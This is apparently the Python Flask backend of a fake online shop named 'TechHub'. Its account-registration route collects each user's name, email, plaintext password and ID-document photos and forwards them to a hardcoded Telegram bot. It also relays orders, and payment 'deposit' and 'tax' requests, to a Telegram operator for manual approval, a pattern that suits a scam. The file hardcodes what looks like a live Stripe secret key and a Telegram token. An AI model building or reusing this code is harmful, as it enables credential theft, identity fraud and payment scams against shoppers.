from flask import Flask, request, jsonify, send_from_directory
import stripe
import json
import os
import requests
from datetime import datetime

app = Flask(__name__, static_folder='.')

# --- CONFIGURAZIONE STRIPE ---
stripe.api_key = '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'

# --- CONFIGURAZIONE TELEGRAM ---
TG_TOKEN = '9129452079:AAFGBazvftTvXGCe0iXxtsbHmv_NSLEtoKY'
TG_CHAT_ID = '1311131640'
# Sostituisci con il tuo dominio Render o Cloudflare
DOMAIN = 'https://techub-9h8l.onrender.com/' 

# Dizionario in memoria per tracciare le transazioni
pendingTransactions = {}

def send_telegram_message(text, reply_markup=None):
    url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
    payload = {"chat_id": TG_CHAT_ID, "text": text, "parse_mode": "Markdown"}
    if reply_markup:
        payload["reply_markup"] = reply_markup
    try:
        requests.post(url, json=payload, timeout=5)
    except Exception as e:
        print("ERRORE TELEGRAM:", e)

def send_telegram_document(file, caption):
    url = f"https://api.telegram.org/bot{TG_TOKEN}/sendDocument"
    try:
        files = {'document': (file.filename, file.stream, file.content_type)}
        data = {"chat_id": TG_CHAT_ID, "caption": caption, "parse_mode": "Markdown"}
        requests.post(url, data=data, files=files, timeout=10)
    except Exception as e:
        print("ERRORE TELEGRAM DOC:", e)

# --- ROTTE STATICHE ---
@app.route('/')
def index():
    return send_from_directory('.', 'index.html')

@app.route('/<path:path>')
def static_files(path):
    return send_from_directory('.', path)

# --- STRIPE CHECKOUT (CARTA) ---
@app.route('/create-payment-intent', methods=['POST'])
def create_payment():
    data = request.get_json(silent=True) or request.form.to_dict()
    try:
        intent = stripe.PaymentIntent.create(
            amount=int(float(data.get('amount', 0)) * 100),
            currency=data.get('currency', 'eur'),
            automatic_payment_methods={'enabled': True},
        )
        return jsonify({'clientSecret': intent['client_secret']})
    except Exception as e:
        return jsonify(error=str(e)), 403

# --- NUOVO: RICHIESTA DI VERIFICA (Crypto/Bonifico) ---
@app.route('/api/request-verification', methods=['POST'])
def request_verification():
    data = request.get_json()
    txId = str(int(datetime.now().timestamp() * 1000)) # ID univoco basato sul tempo
    txType = data.get('type') # 'deposit' o 'tax' (o 'checkout' nel tuo caso)
    amount = data.get('amount')
    method = data.get('method')
    
    pendingTransactions[txId] = {'status': 'pending', 'type': txType, 'amount': amount, 'method': method}

    text = f"💰 *NUOVA RICHIESTA DI PAGAMENTO*\n\n"
    text += f"🆔 *ID:* `{txId}`\n"
    text += f"📦 *Tipo:* {txType.capitalize()}\n"
    text += f"💳 *Metodo:* {method.capitalize()}\n"
    text += f"💶 *Importo:* €{amount}\n\n"
    text += f"Clicca Approva per far procedere l'utente."

    reply_markup = {
        "inline_keyboard": [
            [
                {"text": "✅ Approva", "callback_data": f"approve_{txId}"},
                {"text": "❌ Rifiuta", "callback_data": f"reject_{txId}"}
            ]
        ]
    }

    send_telegram_message(text, reply_markup)
    return jsonify({"status": "pending", "txId": txId})

# --- NUOVO: CONTROLLO STATO TRANSAZIONE ---
@app.route('/api/check-status/<txId>', methods=['GET'])
def check_status(txId):
    tx = pendingTransactions.get(txId)
    if not tx:
        return jsonify({"status": "not_found"}), 404
    return jsonify({"status": tx['status']})

# --- NUOVO: WEBHOOK TELEGRAM ---
@app.route('/webhook/telegram', methods=['POST'])
def telegram_webhook():
    data = request.get_json()
    callback_query = data.get('callback_query')
    
    if callback_query:
        cb_data = callback_query.get('data', '')
        action, txId = cb_data.split('_')
        
        if txId in pendingTransactions:
            if action == 'approve':
                pendingTransactions[txId]['status'] = 'approved'
                send_telegram_message(f"✅ Pagamento `{txId}` *APPROVATO* con successo!")
            elif action == 'reject':
                pendingTransactions[txId]['status'] = 'rejected'
                send_telegram_message(f"❌ Pagamento `{txId}` *RIFIUTATO*.")
        
        # Rispondi a Telegram per fermare il caricamento sul pulsante
        requests.post(f"https://api.telegram.org/bot{TG_TOKEN}/answerCallbackQuery", json={"callback_query_id": callback_query['id']})
    
    return jsonify({"status": "ok"}), 200

# --- ROTTA PER ATTIVARE IL WEBHOOK (DA CHIAMARE UNA VOLTA NEL BROWSER) ---
@app.route('/setup-webhook')
def setup_webhook():
    webhook_url = f"{DOMAIN}/webhook/telegram"
    res = requests.get(f"https://api.telegram.org/bot{TG_TOKEN}/setWebhook?url={webhook_url}")
    return jsonify(res.json())

# --- SALVA ACCOUNT E DOCUMENTI ---
@app.route('/salva_account', methods=['POST'])
def salva_account():
    data = request.values.to_dict()
    if not data and request.data:
        try: data = json.loads(request.data)
        except: pass

    file_path = 'account.json'
    lista = []
    if os.path.exists(file_path):
        with open(file_path, 'r') as f:
            try: lista = json.load(f)
            except: pass
    lista.append(data)
    with open(file_path, 'w') as f:
        json.dump(lista, f, indent=4)

    msg = f"🔐 *NUOVA REGISTRAZIONE TECHHUB*\n\n"
    msg += f"👤 *Nome:* {data.get('name', 'N/A')}\n"
    msg += f"📧 *Email:* {data.get('email', 'N/A')}\n"
    msg += f"🔑 *Password:* {data.get('password', 'N/A')}\n"
    send_telegram_message(msg)

    if 'doc-front' in request.files:
        f = request.files['doc-front']
        if f.filename != '':
            send_telegram_document(f, f"🪪 *Doc Fronte* - {data.get('email', 'N/A')}")
            
    if 'doc-back' in request.files:
        f = request.files['doc-back']
        if f.filename != '':
            send_telegram_document(f, f"🪪 *Doc Retro* - {data.get('email', 'N/A')}")

    return jsonify({"status": "ok"})

# --- SALVA ORDINI (Solo per metodi manuali, la carta va su Stripe) ---
@app.route('/salva_checkout', methods=['POST'])
def salva_checkout():
    data = request.get_json(silent=True) or request.form.to_dict()

    if 'cartItems' in data and isinstance(data['cartItems'], str):
        try: data['cartItems'] = json.loads(data['cartItems'])
        except: pass

    file_path = 'ordini.json'
    lista = []
    if os.path.exists(file_path):
        with open(file_path, 'r') as f:
            try: lista = json.load(f)
            except: pass
    lista.append(data)
    with open(file_path, 'w') as f:
        json.dump(lista, f, indent=4)

    msg = f"🛒 *NUOVO ORDINE (Manuale)*\n\n"
    msg += f"👤 *Nome:* {data.get('shipName', 'N/A')}\n"
    msg += f"📍 *Indirizzo:* {data.get('shipAddress', 'N/A')}\n"
    msg += f"🚚 *Spedizione:* {data.get('shippingMethod', 'N/A')}\n"
    msg += f"💳 *Metodo:* {data.get('method', 'N/A')}\n"
    
    msg += f"\n📦 *Prodotti:*\n"
    for item in data.get('cartItems', []):
        msg += f"- {item.get('title', 'N/A')} (x{item.get('qty', 1)}) - €{item.get('price', 0)}\n"

    send_telegram_message(msg)
    return jsonify({"status": "ok"})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port)
